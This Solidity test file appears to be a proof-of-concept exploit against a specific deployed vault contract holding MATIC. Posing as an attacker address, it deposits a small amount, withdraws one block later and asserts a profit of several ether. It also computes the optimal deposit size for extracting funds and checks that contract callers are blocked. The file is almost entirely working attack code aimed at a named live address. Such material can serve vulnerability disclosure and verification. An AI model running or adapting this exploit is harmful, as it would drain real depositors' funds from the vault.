// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function prank(address) external;
    function deal(address, uint256) external;
    function warp(uint256) external;
    function roll(uint256) external;
}
interface IVault {
    function deposit(address _user, address _provider) external payable;
    function withdraw(address _user, uint256 _shares) external;
    function getUserShares(address) external view returns (uint256);
    function getUserDeposits(address) external view returns (uint256);
    function vaultDeposit() external view returns (uint256 totalDeposit, uint256 maxCapacity, uint256 shares);
    function totalAssets() external view returns (uint256);
    function vaultConfig() external view returns (uint256 predictionPerc,uint256 minPredictionPerc,uint256 withdrawFeeRatio,uint256 performanceFeeRatio,uint256 previousRoundId,uint256 penultimateRoundId,uint256 lockPeriod,string memory supportedCurrency);
    function previewWithdraw(uint256 _shares, address _userAddress) external view returns (uint256 fee, uint256 redeemShares);
    function convertToShares(uint256 _amount) external view returns (uint256);
    function convertToAssets(uint256 _shares) external view returns (uint256);
}
contract ContractCaller159 {
    IVault immutable vault;
    constructor(IVault v) { vault = v; }
    function tryDeposit() external payable returns (bool ok) {
        (ok,) = address(vault).call{value: msg.value}(abi.encodeWithSignature("deposit(address,address)", address(this), address(0)));
    }
}
contract NexterFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant VAULT = 0x8BA54959441124C315843057cA415DA0C815E161;
    address constant ATTACKER = address(0xBEEF);
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function test_exploit_0_1() public {
        IVault vault = IVault(VAULT);
        vm.deal(ATTACKER, 1 ether);
        (uint256 D0,, uint256 S0) = vault.vaultDeposit();
        uint256 A0 = vault.totalAssets();
        (, , uint256 wfee, uint256 pfee, , , uint256 lockPeriod, string memory cur) = vault.vaultConfig();
        emit log_named_uint("A0", A0);
        emit log_named_uint("D0", D0);
        emit log_named_uint("S0", S0);
        emit log_named_uint("withdrawFee", wfee);
        emit log_named_uint("perfFee", pfee);
        emit log_named_uint("lockPeriod", lockPeriod);
        emit log_named_uint("chainid", block.chainid);
        emit log_named_uint("block_number", block.number);
        emit log_named_uint("block_timestamp", block.timestamp);
        require(keccak256(bytes(cur)) == keccak256(bytes("MATIC")), "currency mismatch");
        uint256 depositAmount = 0.1 ether;
        vm.prank(ATTACKER);
        vault.deposit{value: depositAmount}(ATTACKER, address(0));
        uint256 shares = vault.getUserShares(ATTACKER);
        emit log_named_uint("shares_minted", shares);
        (uint256 D1,,) = vault.vaultDeposit();
        emit log_named_uint("D_after_deposit", D1);
        emit log_named_uint("A_after_deposit", vault.totalAssets());
        // negative control: same-block withdraw must revert (strict timestamp inequality)
        vm.prank(ATTACKER);
        (bool sameBlockOk,) = address(vault).call(abi.encodeWithSignature("withdraw(address,uint256)", ATTACKER, shares));
        emit log_named_uint("same_block_withdraw_success", sameBlockOk ? 1 : 0);
        require(!sameBlockOk, "same-block withdraw unexpectedly succeeded");
        vm.warp(block.timestamp + 1);
        vm.roll(block.number + 1);
        uint256 balBefore = ATTACKER.balance;
        vm.prank(ATTACKER);
        vault.withdraw(ATTACKER, shares);
        uint256 balAfter = ATTACKER.balance;
        emit log_named_uint("attacker_start_after_deposit", balBefore);
        emit log_named_uint("attacker_end", balAfter);
        emit log_named_uint("net_gain_wei", balAfter - balBefore);
        require(balAfter - balBefore > 3.1 ether, "profit below expected");
        require(vault.getUserShares(ATTACKER) == 0, "shares not burned");
    }

    function test_boundary_max() public {
        IVault vault = IVault(VAULT);
        vm.deal(ATTACKER, 1 ether);
        (uint256 D0,, ) = vault.vaultDeposit();
        uint256 A0 = vault.totalAssets();
        // Maximum X satisfying redeemShares <= D + X: X <= D^2/(A-2D)
        uint256 x = (D0 * D0) / (A0 - 2 * D0);
        emit log_named_uint("x_max_wei", x);
        uint256 initial = ATTACKER.balance;
        vm.prank(ATTACKER);
        vault.deposit{value: x}(ATTACKER, address(0));
        uint256 shares = vault.getUserShares(ATTACKER);
        emit log_named_uint("shares_minted", shares);
        (uint256 fee, uint256 redeemShares) = vault.previewWithdraw(shares, ATTACKER);
        emit log_named_uint("preview_fee", fee);
        emit log_named_uint("preview_redeemShares", redeemShares);
        (uint256 D1,,) = vault.vaultDeposit();
        emit log_named_uint("totalDeposit_after_deposit", D1);
        require(redeemShares <= D1, "would underflow totalDeposit");
        vm.warp(block.timestamp + 1);
        vm.roll(block.number + 1);
        vm.prank(ATTACKER);
        vault.withdraw(ATTACKER, shares);
        uint256 finalBal = ATTACKER.balance;
        emit log_named_uint("final_balance", finalBal);
        emit log_named_uint("net_profit_vs_initial_wei", finalBal - initial);
        require(finalBal > initial + 3.25 ether, "boundary profit below expectation");
    }

    function test_contract_caller_blocked() public {
        ContractCaller159 c = new ContractCaller159(IVault(VAULT));
        vm.deal(address(this), 1 ether);
        bool ok = c.tryDeposit{value: 0.1 ether}();
        emit log_named_uint("contract_deposit_success", ok ? 1 : 0);
        require(!ok, "contract caller unexpectedly allowed");
    }
}
